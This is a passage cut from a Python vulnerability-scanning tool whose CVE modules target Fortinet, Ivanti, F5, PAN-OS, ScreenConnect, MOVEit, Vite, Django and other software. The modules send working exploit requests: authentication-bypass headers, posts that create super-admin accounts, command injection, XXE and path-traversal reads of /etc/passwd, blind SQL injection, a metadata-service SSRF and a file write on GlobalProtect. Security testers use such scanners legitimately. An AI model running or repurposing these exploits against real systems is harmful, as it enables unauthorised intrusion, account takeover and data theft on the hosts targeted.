                  "url": "http://169.254.169.254/", "access": "proxy"},
            headers={**bypass_h, "Content-Type": "application/json"})
        if r and r.status_code in [200, 201]:
            return make_finding(cve, "HIGH", "grafana",
                "Grafana SSRF — datasource creation successful",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2023_22462(self, url, host_info, bypass_h):
        """CVE-2023-22462 - Grafana Stored XSS"""
        cve = "CVE-2023_22462"
        c = canary()
        r = self.s.get(f"{url}/d/{c}/<script>alert('{c}')</script>",
            headers=bypass_h)
        if r and c in r.text and "<script>" in r.text:
            return make_finding(cve, "HIGH", "grafana",
                "Grafana Stored XSS — canary reflected", url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  FORTINET CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_55591(self, url, host_info, bypass_h):
        """CVE-2024-55591 - Fortinet FortiOS Auth Bypass → Super Admin
        PoC: github.com/watchtowrlabs
        """
        cve = "CVE-2024-55591"
        c = canary()
        # Auth bypass via Node.js websocket module
        paths_to_try = [
            "/api/v2/cmdb/system/admin",
            "/api/v2/monitor/system/status",
        ]
        for path in paths_to_try:
            r = self.s.get(f"{url}{path}",
                headers={**bypass_h,
                    "Content-Type": "application/json",
                    "X-Forwarded-For": "127.0.0.1",
                })
            if r and r.status_code == 200:
                try:
                    data = r.json()
                    if "admin" in str(data).lower() or "status" in data:
                        return make_finding(cve, "CRITICAL", "fortinet",
                            "Fortinet Auth Bypass — admin API accessible",
                            url, str(data)[:200], True)
                except Exception:
                    pass
        # Try creating admin via bypass
        r2 = self.s.post(f"{url}/api/v2/cmdb/system/admin",
            json={"name": c, "password": c, "accprofile": "super_admin"},
            headers={**bypass_h, "Content-Type": "application/json"})
        if r2 and r2.status_code in [200, 201]:
            return make_finding(cve, "CRITICAL", "fortinet",
                "Fortinet Auth Bypass — admin creation succeeded",
                url, f"status:{r2.status_code}", False)
        return None

    def cve_2023_27997(self, url, host_info, bypass_h):
        """CVE-2023-27997 - Fortinet FortiGate SSL-VPN Heap Overflow"""
        cve = "CVE-2023-27997"
        # Check for SSL-VPN portal
        r = self.s.get(f"{url}/remote/login", headers=bypass_h)
        if r and r.status_code == 200 and "FortiGate" in r.text:
            # Version check
            m = re.search(r'FortiGate[/ ]+([0-9.]+)', r.text)
            if m and version_lte(m.group(1), "7.2.4"):
                return make_finding(cve, "CRITICAL", "fortinet",
                    "FortiGate SSL-VPN heap overflow RCE — version vulnerable",
                    url, f"version:{m.group(1)}", False)
            return make_finding(cve, "CRITICAL", "fortinet",
                "FortiGate SSL-VPN portal exposed — check CVE-2023-27997",
                url, "SSL-VPN login accessible", False)
        return None

    def cve_2022_40684(self, url, host_info, bypass_h):
        """CVE-2022-40684 - Fortinet Auth Bypass REST API
        PoC: github.com/horizon3ai
        """
        cve = "CVE-2022-40684"
        c = canary()
        # Auth bypass via crafted HTTP request
        r = self.s.get(f"{url}/api/v2/cmdb/system/admin/admin",
            headers={**bypass_h,
                "User-Agent": "Report Runner",
                "Forwarded": "for=127.0.0.1;by=127.0.0.1;host=test",
            })
        if r and r.status_code == 200:
            try:
                data = r.json()
                if "results" in data or "admin" in str(data).lower():
                    return make_finding(cve, "CRITICAL", "fortinet",
                        "Fortinet Auth Bypass REST API — admin data accessible",
                        url, str(data)[:200], True)
            except Exception:
                pass
        # Try with alternate bypass headers
        r2 = self.s.put(f"{url}/api/v2/cmdb/system/admin/admin",
            json={"ssh-public-key1": f"/*{c}*/"},
            headers={**bypass_h,
                "User-Agent": "Report Runner",
                "Forwarded": "for=\"[127.0.0.1];by=\"[127.0.0.1]\";host=\"[test]\"",
                "Content-Type": "application/json",
            })
        if r2 and r2.status_code in [200, 201]:
            return make_finding(cve, "CRITICAL", "fortinet",
                "Fortinet Auth Bypass via PUT — unauthenticated admin modification",
                url, f"status:{r2.status_code}", False)
        return None

    def cve_2021_22123(self, url, host_info, bypass_h):
        """CVE-2021-22123 - Fortinet FortiWeb RCE via command injection"""
        cve = "CVE-2021-22123"
        c = canary()
        r = self.s.post(f"{url}/api/v2.0/log/logdownload",
            data={"mkey": f"|echo {c}|"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r and c in r.text:
            return make_finding(cve, "CRITICAL", "fortinet",
                "FortiWeb RCE — command injection confirmed", url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  IVANTI CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_21887(self, url, host_info, bypass_h):
        """CVE-2024-21887 - Ivanti ICS Command Injection"""
        cve = "CVE-2024-21887"
        c = canary()
        r = self.s.get(f"{url}/api/v1/totp/user-backup-code/../../cmd;echo {c}",
            headers=bypass_h)
        if r and c in r.text:
            return make_finding(cve, "CRITICAL", "ivanti",
                "Ivanti ICS Command Injection — canary echoed", url, f"canary:{c}", True)
        return None

    def cve_2023_46805(self, url, host_info, bypass_h):
        """CVE-2023-46805 - Ivanti Connect Secure Auth Bypass
        PoC: github.com/dray92
        """
        cve = "CVE-2023-46805"
        # Auth bypass via endpoint filter bypass
        bypass_paths = [
            "/api/v1/totp/user-backup-code",
            "/api/v1/configuration/users/user-roles/user-role",
        ]
        for path in bypass_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                try:
                    data = r.json()
                    if "data" in data or "result" in data:
                        return make_finding(cve, "CRITICAL", "ivanti",
                            "Ivanti ICS Auth Bypass — API accessible without auth",
                            url, str(data)[:200], True)
                except Exception:
                    pass
        return None

    def cve_2024_22024(self, url, host_info, bypass_h):
        """CVE-2024-22024 - Ivanti ICS XXE"""
        cve = "CVE-2024-22024"
        xxe = """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>"""
        r = self.s.post(f"{url}/dana-na/jam/getComponent.cgi",
            data=xxe,
            headers={**bypass_h, "Content-Type": "text/xml"})
        if r and r.status_code == 200 and "root:" in r.text:
            return make_finding(cve, "HIGH", "ivanti",
                "Ivanti XXE — /etc/passwd exposed", url, r.text[:200], True)
        return None

    def cve_2021_22893(self, url, host_info, bypass_h):
        """CVE-2021-22893 - Ivanti Pulse Secure RCE auth bypass"""
        cve = "CVE-2021-22893"
        r = self.s.get(f"{url}/dana-na/auth/saml-endpoint.cgi?realm=Users",
            headers=bypass_h)
        if r and r.status_code == 200 and ("Pulse" in r.text or "Ivanti" in r.text):
            # Auth bypass test
            r2 = self.s.get(f"{url}/dana/home/starter0.cgi",
                headers={**bypass_h, "Cookie": "DSID=randomvalue"})
            if r2 and r2.status_code == 200 and "session" in r2.text.lower():
                return make_finding(cve, "CRITICAL", "ivanti",
                    "Ivanti Pulse Secure RCE — auth bypass endpoint accessible",
                    url, f"status:{r2.status_code}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  CRUSHFTP CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_4040(self, url, host_info, bypass_h):
        """CVE-2024-4040 - CrushFTP SSTI → VFS escape → file read
        PoC: github.com/Stuub
        """
        cve = "CVE-2024-4040"
        c = canary()
        # SSTI via server-side template injection in file listing
        ssti_payloads = [
            "{7*7}",
            "<INCLUDE>/etc/passwd</INCLUDE>",
            "<%=7*7%>",
        ]
        for payload in ssti_payloads:
            r = self.s.get(f"{url}/WebInterface/login.html",
                headers={**bypass_h, "Cookie": f"CrushAuth={payload}"})
            if r and "49" in r.text:
                return make_finding(cve, "CRITICAL", "crushftp",
                    "CrushFTP SSTI — template injection confirmed (7*7=49)",
                    url, f"payload:{payload}", True)

        # Try VFS escape for file read
        for path in [
            "/WebInterface/function/?command=getUsername&path=../../../etc/passwd",
            "/UserInterface/function/?command=getUsername&path=../../../etc/passwd",
        ]:
            r2 = self.s.get(f"{url}{path}", headers=bypass_h)
            if r2 and r2.status_code == 200 and "root:" in r2.text:
                return make_finding(cve, "CRITICAL", "crushftp",
                    "CrushFTP VFS escape — /etc/passwd exposed",
                    url, r2.text[:200], True)
        return None

    def cve_2023_43177(self, url, host_info, bypass_h):
        """CVE-2023-43177 - CrushFTP Unauth File Read"""
        cve = "CVE-2023-43177"
        r = self.s.get(f"{url}/WebInterface/function/?command=getUsername&path=../../etc/passwd",
            headers=bypass_h)
        if r and r.status_code == 200 and "root:" in r.text:
            return make_finding(cve, "CRITICAL", "crushftp",
                "CrushFTP Unauth File Read — /etc/passwd exposed",
                url, r.text[:200], True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  DJANGO CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_38875(self, url, host_info, bypass_h):
        """CVE-2024-38875 - Django ReDoS"""
        cve = "CVE-2024-38875"
        # ReDoS via long repeated input
        payload = "a" * 10000 + "!"
        start = time.time()
        r = self.s.get(f"{url}/?email={urllib.parse.quote(payload)}",
            headers=bypass_h)
        elapsed = time.time() - start
        if elapsed > 8:
            return make_finding(cve, "HIGH", "django",
                "Django ReDoS — excessive response time with long repeated input",
                url, f"delay:{elapsed:.1f}s", True)
        return None

    def cve_2023_41164(self, url, host_info, bypass_h):
        """CVE-2023-41164 - Django DoS via internationalization"""
        cve = "CVE-2023-41164"
        body = host_info.get("body", "")
        # Check Django version from error pages
        if "Django" in body:
            m = re.search(r'Django ([0-9.]+)', body)
            if m and version_in_range(m.group(1), "4.2.0", "4.2.9"):
                return make_finding(cve, "HIGH", "django",
                    "Django DoS via i18n — version in vulnerable range",
                    url, f"version:{m.group(1)}", False)
        return None

    def cve_2022_28346(self, url, host_info, bypass_h):
        """CVE-2022-28346 - Django SQLi via QuerySet.annotate"""
        cve = "CVE-2022-28346"
        # Test SQLi via common Django endpoints
        c = canary()
        for path in ["/api/", "/api/users/", "/search/"]:
            r = self.s.get(f"{url}{path}?order=id)--",
                headers=bypass_h)
            baseline = self.s.raw_get(f"{url}{path}?order=id")
            if r and baseline and r.status_code == 200 and baseline.status_code == 200:
                if abs(len(r.text) - len(baseline.text)) > 100:
                    return make_finding(cve, "HIGH", "django",
                        "Django SQLi via annotate ordering parameter",
                        url, f"path:{path}", False)
        return None

    def cve_2021_44420(self, url, host_info, bypass_h):
        """CVE-2021-44420 - Django SuspiciousOperation bypass"""
        cve = "CVE-2021-44420"
        for path in ["/admin/", "/admin/auth/user/"]:
            r = self.s.get(f"{url}{path}",
                headers={**bypass_h, "X-Forwarded-Host": f"attacker.com#{canary()}"},
                allow_redirects=False)
            if r and r.status_code in [301, 302]:
                loc = r.headers.get("Location", "")
                if "attacker.com" in loc:
                    return make_finding(cve, "HIGH", "django",
                        "Django SuspiciousOperation bypass — Host header injection",
                        url, f"Location: {loc}", True)
        return None

    def cve_2019_6975(self, url, host_info, bypass_h):
        """CVE-2019-6975 - Django Memory Exhaustion"""
        cve = "CVE-2019_6975"
        # Check Django version
        body = host_info.get("body", "")
        m = re.search(r'Django ([0-9.]+)', body)
        if m and version_lte(m.group(1), "2.1.4"):
            return make_finding(cve, "HIGH", "django",
                "Django memory exhaustion (version vulnerable)",
                url, f"version:{m.group(1)}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  NODE.JS / EXPRESS CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_52798(self, url, host_info, bypass_h):
        """CVE-2024-52798 - Express path-to-regexp ReDoS"""
        cve = "CVE-2024-52798"
        # ReDoS via crafted path parameter
        payload = "/" + "a" * 5000 + "/"
        start = time.time()
        r = self.s.get(f"{url}{payload}", headers=bypass_h)
        elapsed = time.time() - start
        if elapsed > 8:
            return make_finding(cve, "HIGH", "nodejs",
                "Express path-to-regexp ReDoS — high latency with crafted path",
                url, f"delay:{elapsed:.1f}s", True)
        return None

    def cve_2024_45590(self, url, host_info, bypass_h):
        """CVE-2024-45590 - Express body-parser DoS"""
        cve = "CVE-2024-45590"
        # Nested JSON DoS
        nested = '{"a":' * 500 + '1' + '}' * 500
        start = time.time()
        r = self.s.post(f"{url}/",
            data=nested,
            headers={**bypass_h, "Content-Type": "application/json"})
        elapsed = time.time() - start
        if elapsed > 8:
            return make_finding(cve, "HIGH", "nodejs",
                "Express body-parser DoS — high latency with nested JSON",
                url, f"delay:{elapsed:.1f}s", True)
        return None

    def cve_2024_22019(self, url, host_info, bypass_h):
        """CVE-2024-22019 - Node.js undici HTTP header injection"""
        cve = "CVE-2024-22019"
        c = canary()
        # HTTP/1.1 header injection via undici
        r = self.s.get(f"{url}/api/proxy?url=http://example.com%0d%0aX-Injected:{c}",
            headers=bypass_h)
        if r and c in str(r.headers):
            return make_finding(cve, "HIGH", "nodejs",
                "Node.js undici header injection — custom header in response",
                url, f"injected header:{c}", True)
        return None

    def cve_2023_30590(self, url, host_info, bypass_h):
        """CVE-2023-30590 - Node.js crypto key generation bypass"""
        cve = "CVE-2023-30590"
        powered = host_info.get("powered", "")
        if "Node" in powered:
            m = re.search(r'([0-9]+)\.[0-9]+', powered)
            if m and int(m.group(1)) in [18, 20] and version_lte(powered.split("/")[-1] if "/" in powered else "0", "20.3.0"):
                return make_finding(cve, "HIGH", "nodejs",
                    "Node.js crypto key generation bypass — version in vulnerable range",
                    url, f"Node.js: {powered}", False)
        return None

    def cve_2023_32002(self, url, host_info, bypass_h):
        """CVE-2023-32002 - Node.js Module Loading Bypass"""
        cve = "CVE-2023_32002"
        powered = host_info.get("powered", "")
        if "Node" in powered and version_lte(powered.replace("Node.js/",""), "20.4.0"):
            return make_finding(cve, "HIGH", "nodejs",
                "Node.js module policy bypass — version potentially vulnerable",
                url, f"Node: {powered}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  VITE CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_23331(self, url, host_info, bypass_h):
        """CVE-2024-23331 - Vite Dev Server File Bypass"""
        cve = "CVE-2024-23331"
        payloads = [
            "/@fs/etc/passwd",
            "/@fs/etc/passwd?import",
        ]
        for p in payloads:
            r = self.s.get(f"{url}{p}", headers=bypass_h)
            if r and r.status_code == 200 and ("root:" in r.text or "nobody:" in r.text):
                return make_finding(cve, "HIGH", "vite",
                    "Vite dev server file read bypass — /etc/passwd exposed",
                    url, r.text[:200], True)
        return None

    def cve_2024_31207(self, url, host_info, bypass_h):
        """CVE-2024-31207 - Vite Path Traversal"""
        cve = "CVE-2024-31207"
        payloads = [
            "/.%2e/.%2e/.%2e/etc/passwd",
            "/../../../etc/passwd?v=1",
        ]
        for p in payloads:
            r = self.s.get(f"{url}{p}", headers=bypass_h)
            if r and r.status_code == 200 and "root:" in r.text:
                return make_finding(cve, "HIGH", "vite",
                    "Vite path traversal — /etc/passwd exposed",
                    url, r.text[:200], True)
        return None

    def cve_2025_30208(self, url, host_info, bypass_h):
        """CVE-2025-30208 - Vite Arbitrary File Read via ?import&raw
        PoC: multiple GitHub repos
        """
        cve = "CVE-2025-30208"
        payloads = [
            "/@fs/etc/passwd?import&raw",
            "/@fs/etc/hosts?import&raw",
            "/@fs/proc/version?import&raw",
        ]
        for p in payloads:
            r = self.s.get(f"{url}{p}", headers=bypass_h)
            if r and r.status_code == 200 and ("root:" in r.text or "linux" in r.text.lower()):
                return make_finding(cve, "CRITICAL", "vite",
                    "Vite arbitrary file read via ?import&raw — file system exposed",
                    url, r.text[:200], True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  NGINX CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2021_23017(self, url, host_info, bypass_h):
        """CVE-2021-23017 - Nginx DNS Resolver Off-by-One RCE"""
        cve = "CVE-2021-23017"
        server = host_info.get("server", "")
        m = re.search(r'nginx/([0-9.]+)', server, re.IGNORECASE)
        if m and version_lte(m.group(1), "1.20.0"):
            return make_finding(cve, "CRITICAL", "nginx",
                "Nginx DNS resolver off-by-one RCE — version in vulnerable range",
                url, f"nginx: {m.group(1)}", False)
        return None

    def cve_2019_9511(self, url, host_info, bypass_h):
        """CVE-2019-9511 - Nginx HTTP/2 DoS"""
        cve = "CVE-2019-9511"
        server = host_info.get("server", "")
        scheme = host_info.get("scheme", "")
        m = re.search(r'nginx/([0-9.]+)', server, re.IGNORECASE)
        if m and version_lte(m.group(1), "1.17.2") and scheme == "https":
            return make_finding(cve, "HIGH", "nginx",
                "Nginx HTTP/2 DoS (Data Dribble) — version and HTTPS confirm risk",
                url, f"nginx: {m.group(1)}", False)
        return None

    def cve_2022_41741(self, url, host_info, bypass_h):
        """CVE-2022-41741 - Nginx auth bypass + file write via mp4 module"""
        cve = "CVE-2022-41741"
        server = host_info.get("server", "")
        m = re.search(r'nginx/([0-9.]+)', server, re.IGNORECASE)
        if m and version_lte(m.group(1), "1.23.1"):
            # Check if mp4 module is active (sends range request to mp4 file)
            r = self.s.get(f"{url}/test.mp4",
                headers={**bypass_h, "Range": "bytes=0-"})
            if r and r.status_code == 200 and len(r.content) > 0:
                return make_finding(cve, "HIGH", "nginx",
                    "Nginx mp4 module accessible — auth bypass possible",
                    url, f"nginx:{m.group(1)} mp4 accessible", False)
        return None



    # ═══════════════════════════════════════════════════════════════════
    #  MOVEIT TRANSFER
    # ═══════════════════════════════════════════════════════════════════

    def cve_2023_34362(self, url, host_info, bypass_h):
        """CVE-2023-34362 MOVEit Transfer SQLi to RCE (unauth)"""
        cve = "CVE-2023-34362"
        c = canary()
        r = self.s.get(f"{url}/human.aspx", headers=bypass_h)
        if not r:
            r = self.s.get(f"{url}/", headers=bypass_h)
        if not (r and ("MOVEit" in r.text or "moveit" in r.text.lower())):
            return None
        csrf = ""
        r2 = self.s.get(f"{url}/guestaccess.aspx", headers=bypass_h)
        if r2:
            m = re.search(r'__VIEWSTATE[^>]+value="([^"]+)"', r2.text)
            if m:
                csrf = m.group(1)
        start = time.time()
        self.s.post(f"{url}/guestaccess.aspx",
            data={"__VIEWSTATE": csrf, "browsertype": "ie",
                  "username": "' AND WAITFOR DELAY '0:0:3'-- -", "password": "test"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        elapsed = time.time() - start
        if elapsed >= 2.8:
            return make_finding(cve, "CRITICAL", "moveit",
                "MOVEit Transfer SQLi time-based blind (3s delay confirmed)", url, f"delay:{elapsed:.1f}s", True)
        return make_finding(cve, "CRITICAL", "moveit",
            "MOVEit Transfer accessible - potentially vulnerable", url, "MOVEit interface", False)

    # ═══════════════════════════════════════════════════════════════════
    #  ADOBE COLDFUSION
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_20767(self, url, host_info, bypass_h):
        """CVE-2024-20767 Adobe ColdFusion Unauth Admin Bypass"""
        cve = "CVE-2024-20767"
        r = self.s.get(f"{url}/CFIDE/administrator/index.cfm", headers=bypass_h)
        if not (r and "ColdFusion" in r.text):
            r = self.s.get(f"{url}/CFIDE/", headers=bypass_h)
        if not (r and "ColdFusion" in r.text):
            return None
        for path in ["/CFIDE/administrator/index.cfm?locale=../../CFIDE/administrator/enter.cfm",
                     "/cf_scripts/scripts/ajax/cfdump/index.cfm"]:
            r2 = self.s.get(f"{url}{path}", headers=bypass_h)
            if r2 and r2.status_code == 200 and "ColdFusion" in r2.text:
                return make_finding(cve, "CRITICAL", "coldfusion",
                    "ColdFusion Unauth Admin Bypass via path manipulation", url, f"path:{path}", False)
        return None

    # ═══════════════════════════════════════════════════════════════════
    #  CITRIX NETSCALER BLEED
    # ═══════════════════════════════════════════════════════════════════

    def cve_2023_4966(self, url, host_info, bypass_h):
        """CVE-2023-4966 Citrix Bleed Session Token Leak"""
        cve = "CVE-2023-4966"
        body = host_info.get("body", "")
        hdrs = host_info.get("headers", {})
        indicators = ["Citrix" in body, "NetScaler" in body,
                      "NSC_" in str(hdrs.get("Set-Cookie", "")), "/logon/LogonPoint" in body]
        if not any(indicators):
            r = self.s.get(f"{url}/citrix/StoreWeb/", headers=bypass_h)
            if r and r.status_code != 404:
                indicators.append(True)
        if not any(indicators):
            return None
        for path in ["/oauth/idp/.well-known/openid-configuration", "/nf/auth/doAuthentication.do"]:
            r2 = self.s.get(f"{url}{path}", headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "CRITICAL", "citrix",
                    "Citrix NetScaler OAuth endpoint accessible - evaluate Bleed", url, f"path:{path}", False)
        return None

    # ═══════════════════════════════════════════════════════════════════
    #  F5 BIG-IP
    # ═══════════════════════════════════════════════════════════════════

    def cve_2023_46747(self, url, host_info, bypass_h):
        """CVE-2023-46747 F5 BIG-IP Auth Bypass to RCE"""
        cve = "CVE-2023-46747"
        body = host_info.get("body", "")
        if not any(x in body for x in ["BIG-IP", "F5", "/tmui/"]):
            r = self.s.get(f"{url}/tmui/login.jsp", headers=bypass_h)
            if not (r and ("BIG-IP" in r.text or "F5" in r.text)):
                return None
        c = canary()
        r2 = self.s.get(
            f"{url}/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd",
            headers=bypass_h)
        if r2 and r2.status_code == 200 and "root:" in r2.text:
            return make_finding(cve, "CRITICAL", "f5bigip",
                "F5 BIG-IP Auth Bypass - /etc/passwd read via TMUI", url, r2.text[:150], True)
        r3 = self.s.post(f"{url}/mgmt/tm/util/bash",
            json={"command": "run", "utilCmdArgs": f"-c 'echo {c}'"},
            headers={**bypass_h, "Content-Type": "application/json", "Authorization": "Basic YWRtaW46"})
        if r3 and c in r3.text:
            return make_finding(cve, "CRITICAL", "f5bigip",
                "F5 BIG-IP RCE via bash API", url, f"canary:{c}", True)
        return make_finding(cve, "CRITICAL", "f5bigip",
            "F5 BIG-IP TMUI detected - check auth bypass", url, "TMUI accessible", False)

    # ═══════════════════════════════════════════════════════════════════
    #  CHECK POINT VPN
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_24919(self, url, host_info, bypass_h):
        """CVE-2024-24919 Check Point VPN Arbitrary File Read"""
        cve = "CVE-2024-24919"
        body = host_info.get("body", "")
        if not any(x in body for x in ["Check Point", "checkpoint", "/sslvpn/"]):
            r = self.s.get(f"{url}/clients/", headers=bypass_h)
            if not (r and "Check Point" in r.text):
                return None
        r2 = self.s.post(f"{url}/clients/MyCRL",
            data={"aCSHFHandler": "/../../../../../../../etc/passwd"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r2 and r2.status_code == 200 and "root:" in r2.text:
            return make_finding(cve, "CRITICAL", "checkpoint",
                "Check Point VPN File Read - /etc/passwd exposed", url, r2.text[:200], True)
        return make_finding(cve, "HIGH", "checkpoint",
            "Check Point VPN portal detected - evaluate CVE-2024-24919", url, "interface accessible", False)

    # ═══════════════════════════════════════════════════════════════════
    #  SCREENCONNECT
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_1709(self, url, host_info, bypass_h):
        """CVE-2024-1709 ScreenConnect Authentication Bypass"""
        cve = "CVE-2024-1709"
        body = host_info.get("body", "")
        if not any(x in body for x in ["ScreenConnect", "ConnectWise", "screenconnect"]):
            r = self.s.get(f"{url}/Administration/", headers=bypass_h)
            if not (r and ("ScreenConnect" in r.text or "ConnectWise" in r.text)):
                return None
        c = canary()
        r2 = self.s.get(f"{url}/SetupWizard.aspx/{c}", headers=bypass_h)
        if r2 and r2.status_code == 200 and "setup" in r2.text.lower():
            return make_finding(cve, "CRITICAL", "screenconnect",
                "ScreenConnect Auth Bypass - SetupWizard accessible", url, "SetupWizard path accepted", True)
        r3 = self.s.post(f"{url}/SetupWizard.aspx/{c}",
            data={"Step": "2", "AdminUsername": c, "AdminPassword": "P@ssw0rd1!"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r3 and r3.status_code in [200, 302]:
            return make_finding(cve, "CRITICAL", "screenconnect",
                "ScreenConnect SetupWizard POST responded", url, f"status:{r3.status_code}", False)
        return None

    # ═══════════════════════════════════════════════════════════════════
    #  PAN-OS GLOBALPROTECT
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_3400(self, url, host_info, bypass_h):
        """CVE-2024-3400 PAN-OS GlobalProtect Command Injection (CVSS 10)"""
        cve = "CVE-2024-3400"
        body = host_info.get("body", "")
        if not any(x in body for x in ["GlobalProtect", "Palo Alto", "/global-protect/"]):
            found = False
            for path in ["/global-protect/login.esp", "/ssl-vpn/login.esp"]:
                r = self.s.get(f"{url}{path}", headers=bypass_h)
                if r and ("GlobalProtect" in r.text or "Palo Alto" in r.text):
                    found = True
                    break
            if not found:
                return None
        c = canary()
        sessid = f"/../../../var/appweb/sslvpndocs/global-protect/{c}.txt"
        self.s.get(f"{url}/global-protect/login.esp",
            headers={**bypass_h, "Cookie": f"SESSID={sessid}"})
        r2 = self.s.get(f"{url}/global-protect/{c}.txt", headers=bypass_h)
        if r2 and r2.status_code == 200:
            return make_finding(cve, "CRITICAL", "panos",
                "PAN-OS GlobalProtect Command Injection - file write confirmed", url, f"file:{c}.txt", True)
        return make_finding(cve, "CRITICAL", "panos",
            "PAN-OS GlobalProtect portal detected - evaluate CVE-2024-3400", url, "GlobalProtect accessible", False)

    # ═══════════════════════════════════════════════════════════════════
    #  OPENMETADATA
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_28255(self, url, host_info, bypass_h):
        """CVE-2024-28255 OpenMetadata Auth Bypass + SpEL SSTI to RCE"""
        cve = "CVE-2024-28255"
        body = host_info.get("body", "")
        if "OpenMetadata" not in body and "openmetadata" not in body.lower():
            r = self.s.get(f"{url}/api/v1/system/config/jwks", headers=bypass_h)
            if not (r and r.status_code == 200):
                return None
        c = canary()
        r2 = self.s.get(f"{url}/api/v1/users?limit=1",
            headers={**bypass_h, "Authorization": "Bearer None"})
        if r2 and r2.status_code == 200:
            try:
                data = r2.json()
                if "data" in data or "hits" in data:
                    return make_finding(cve, "CRITICAL", "openmetadata",
                        "OpenMetadata Auth Bypass - user data without valid JWT", url, str(data)[:200], True)
            except Exception:
                pass
        r3 = self.s.post(f"{url}/api/v1/bots",
            json={"name": c, "botUser": {"name": "${7*7}", "displayName": "${7*7}"}},
            headers={**bypass_h, "Content-Type": "application/json", "Authorization": "Bearer None"})
        if r3 and r3.status_code in [200, 201] and "49" in r3.text:
            return make_finding(cve, "CRITICAL", "openmetadata",
                "OpenMetadata SpEL SSTI - 7*7 evaluated to 49", url, f"canary:{c}", True)
        return None

    # ═══════════════════════════════════════════════════════════════════
    #  ROUNDCUBE WEBMAIL
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_37383(self, url, host_info, bypass_h):
        """CVE-2024-37383 Roundcube XSS via SVG email (exploited in wild)"""
        cve = "CVE-2024-37383"
        body = host_info.get("body", "")
        if not any(x in body for x in ["Roundcube", "roundcube", "rcmloginuser"]):
            r = self.s.get(f"{url}/?_task=login", headers=bypass_h)
            if not (r and "Roundcube" in r.text):
                return None
        r2 = self.s.get(f"{url}/CHANGELOG", headers=bypass_h)
        if r2 and r2.status_code == 200:
            m = re.search(r'RELEASE ([0-9.]+)', r2.text)
            if m and version_lte(m.group(1), "1.6.7"):
                return make_finding(cve, "HIGH", "roundcube",
                    "Roundcube SVG XSS - version in vulnerable range", url, f"version:{m.group(1)}", False)
        return make_finding(cve, "HIGH", "roundcube",
            "Roundcube detected - evaluate XSS exposure", url, "Roundcube login accessible", False)

    def cve_2023_43770(self, url, host_info, bypass_h):
        """CVE-2023-43770 Roundcube XSS href - exploited by APT28"""
        cve = "CVE-2023-43770"
        body = host_info.get("body", "")
        if not any(x in body for x in ["Roundcube", "rcmloginuser", "roundcube"]):
            return None
        r = self.s.get(f"{url}/CHANGELOG", headers=bypass_h)
        if r and r.status_code == 200:
            m = re.search(r'RELEASE ([0-9.]+)', r.text)
            if m and version_lte(m.group(1), "1.6.3"):
                return make_finding(cve, "HIGH", "roundcube",
                    "Roundcube APT28 XSS (CVE-2023-43770) - version matches", url, f"version:{m.group(1)}", False)
        return None

    # ═══════════════════════════════════════════════════════════════════
    #  PHP ICONV
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_2961(self, url, host_info, bypass_h):
        """CVE-2024-2961 PHP iconv Buffer Overflow to RCE via LFI chain"""
        cve = "CVE-2024-2961"
        powered = host_info.get("powered", "")
        m = re.search(r'PHP/([0-9.]+)', powered)
        if not m or not version_lte(m.group(1), "8.3.4"):
            return None
        filter_chain = (
            "php://filter/convert.iconv.UTF8.CSISO2022KR"
            "|convert.base64-encode|convert.iconv.UTF8.UTF7"
            "|convert.base64-decode/resource=/etc/passwd"
        )
        for param in ["page", "file", "include", "template", "path"]:
            r = self.s.get(f"{url}/", params={param: filter_chain}, headers=bypass_h)
            if r and r.status_code == 200 and "root:" in r.text:
                return make_finding(cve, "CRITICAL", "php",
                    "PHP iconv LFI chain - /etc/passwd via filter", url, r.text[:200], True)
        return make_finding(cve, "HIGH", "php",
            "PHP iconv buffer overflow - version vulnerable (RCE via LFI chain)", url, f"PHP:{m.group(1)}", False)

    # ═══════════════════════════════════════════════════════════════════
    #  JENKINS AGENT FILE READ
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_43044(self, url, host_info, bypass_h):
        """CVE-2024-43044 Jenkins Agent-to-Controller Arbitrary File Read"""
        cve = "CVE-2024-43044"
        version = host_info.get("headers", {}).get("X-Jenkins", "")
        if not version:
            r = self.s.get(f"{url}/api/json", headers=bypass_h)
            if r and r.status_code == 200:
                mv = re.search(r'"version":"([0-9.]+)"', r.text)
                if mv:
                    version = mv.group(1)
        if not version or not version_lte(version, "2.470"):
            return None
        r2 = self.s.get(f"{url}/jnlpJars/agent.jar", headers=bypass_h)
        if r2 and r2.status_code == 200:
            return make_finding(cve, "HIGH", "jenkins",
                "Jenkins Agent File Read - agent.jar accessible, version in range", url, f"version:{version}", False)
        return make_finding(cve, "HIGH", "jenkins",
